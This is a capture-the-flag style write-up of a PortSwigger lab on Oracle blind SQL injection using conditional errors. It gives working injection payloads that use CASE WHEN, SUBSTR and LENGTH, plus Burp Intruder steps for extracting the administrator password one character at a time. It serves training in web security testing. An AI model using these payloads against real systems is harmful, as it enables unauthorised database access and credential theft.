hello 



this lab of sql injection target type of blind sql injection (conditional errors) which is directed by break query as first then see response. 


there are types of Blind SQL injection:

  -  Conditional Response blind SQL injection
  -  conditional errors blind SQL injection
  -  Time Delay blind SQL injection
  -  Out-of-Band blind SQL injection



this lab targets conditional errors blind SQL injection.


Let’s click on Gifts button and then use its request within Burp Repeater to inject a bad character into category parameter.


Ok, by now you got access to the lab’s welcome screen inviting you to hack




![2](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/5f3360e2-cddf-4648-9dee-2b7e5df4858f)






As in the previous lab, we need to extract admin credentials from the lab’s SQL database. A brief summary of steps needed for doing that:


   1) Find SQLi entry point
   2) Determine database type (oracle-MySQL-Microsoft--...)
   3) Identify amount of active columns
   4) Determine the type of Data Base in use
   5) Identify table and column names
   6) Extract credentials




Let’s click on Gift button then send to repeater . check tracking id field, adding single quotation and see what happen:





![1](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/8f872030-15cc-4377-b956-8ea5db68ca7f)







A syntax error [500 Internal Server Error] was received. error display in response request. now add two quotations:




![2](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/59bb86e7-95fa-42bd-bab6-f27eb73718cf)




Verify that the error disappears. this mean that we can control the syntax that has been sending to server.

- for example can send condition and when the condition is successfully it appears error  

- if the first character in password admin is a. divide 1/0 , this condition will be appending error with eternal server error in responding if 
  character a in password administrator exists. if not exist responding will be ok. 






****






my control in database is based on errors that coming from database 



now try adding other queries after first query and this queries maybe make error. 





open cheat cheat from this link https://portswigger.net/web-security/sql-injection/cheat-sheet to get query quickly and editing based on scenario. 

we will try the quiries in Conditional errors field 








![3](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/21a46fc3-908d-4502-aba8-084922d664fe)


Query:  SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual 

- Explain: in this query execute first condition (for example first charcutier of admin password) and if this exist the second condition will execute (1/0) and result is[enternal server error].
if the first condition does not exist it will ignore second condition (TO_CHAR(1/0)) and will execute the last of the queries (ELSE NULL END FROM dual)







****






now we need determine type of database.  add our query this will as following:


'||(SELECT '')||' 



![4](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/93925637-aeaf-4546-8e21-03812a61055e)





[500 Internal Server Error] In this case, notice that the query still appears to be invalid. This may be due to the database type - try specifying a predictable table name in the query: 





![5](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/fe9d4425-3faf-4493-b59d-57f318a771be)







this indicate that database type is Oracle because adding From Dual 

because in oracle when select value it should identify specific column and the column can select this value from it .





****





 Now that you've crafted what appears to be a valid query, try submitting an invalid query while still preserving valid SQL syntax. For example, try querying a non-existent table name: 




![6](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/26556461-ae20-41e6-9c19-07f48b6aa006)






 This time, an error is returned. This behavior strongly suggests that your injection is being processed as a SQL query by the back-end. 




****





now add query as following :


'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'







![7](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/571f2282-49a6-4991-9237-11d2c8af8840)






'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'


- explain: breaking query with single quote ' and use operator with || for parsing query. then used first condition to check if this query true or false 
if query true it will execute second condition and ignore the rest of query.
if first condition is false it will ignore the second conation and will execute the rest of condition.

- in our situation first condition (1=2) is false . the second condition (TO_CHAR(1/0)) will be ignored. and the last condition will be execute (ELSE '' END FROM users WHERE username='administrator')||')



this mean it will check if administrator username is exist inside users table if exist will be ok if not  ill be 500 internal server error 








****



now we need to detect length of password of administrator user. in database there is function called LENGTH this can count how many characters are in the password of the administrator user.



we will be editing in previous query to adding length function replace of (1=2)




previous query       >>> '||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'



new changing query   >>> '||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'








add query and see what hppen :




![8](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/a4f86dd9-74ec-4213-88c4-9e56428daa6b)







now we get error because condition is indicated that password is larger than 1 and number 1 is smaller than main number of length . we atill add numer until we get OK in response, and this illustrate length of password 



change number that coming after (>)


Query: '||(SELECT CASE WHEN LENGTH(password)>2 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'


![9](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/7bcafb2a-e522-4572-a469-6471415f5d08)



still 500 internal server error. this mean password is larger than 2 characters . still add until get OK in response 



I get 500 internal server error until 19 character length add as following:



![10](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/a8b41c98-a2c8-423a-a6a1-b878d47b584d)




- if add character length 20 it will get ok this mean length of password is 19 character 



![11](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/49b790f4-b266-4001-b740-443e6e90d05d)







****






- Note: another method of detecting length of password is using intruder. send request to intruder, then select number that after (>)




![12](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/6fca051d-136a-4015-a642-899b411f66f7)





goto payload. then payload settings. then add 25 







![13](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/372965e2-3c3e-4306-b3ba-90c08dbe931e)







start attack 




![15](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/49cfc0c3-2705-4054-960c-42f84462e041)







-all of status code with 500 Internal Server Error has length of password. after that 200 ok this mean length of password is larger than 19 characters






****






now we need to detect every single character of password we will use substr . The Oracle SUBSTR() function extracts a substring from a string of password.
as we did in previous query, we will change the first condition as following:




-previous query       >>> '||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'



-new changing query   >>> '||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'



 
- Query   :  '||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'

- explain :  first we beak query with single quote (') then use substr to determine extract every single character in password. inside bracket has password this is column that has character password then has two numbers for detecting from 1 to anything but in this situation we will use first number that comes after password for changing this number in burp intruder then comparing charachter password with a that come after (=) . if this true will be get error if not result will be 200 OK




- now send request to intruder,  press on add butom a  






![16](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/4043cbdc-4926-47d1-b044-994e64fb8f8b)








- go to payloads > payload settings  and choose from 0-9 and a-z 





![17](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/dde851be-3704-4f3c-beba-627509129d40)
 







start attack 






![18](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/8ee23dae-4e30-42b7-a203-5faced5210b2)







ntice that all of requests are 200 OK but there is one request hass 500internal server error this mean thia password and our query has successfully. 






change number in function query to number 2 







![19](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/3bf9d940-72c9-44dc-91c7-e52f032a492a)








start attack. we will see the same in previous attack we get second character of administrator password. keep going changing number in query function until just get 200 OK in all of request. this will be 19 character length.  





![20](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/704c78a4-1de0-41a8-bd29-ac81ec91ab54)


keep going and changing 




save password in note.



****



after getting password go to login page 



![last](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/cb524895-1871-4b61-a6e7-e5a83777fda9)





now we solve the lab 🥇 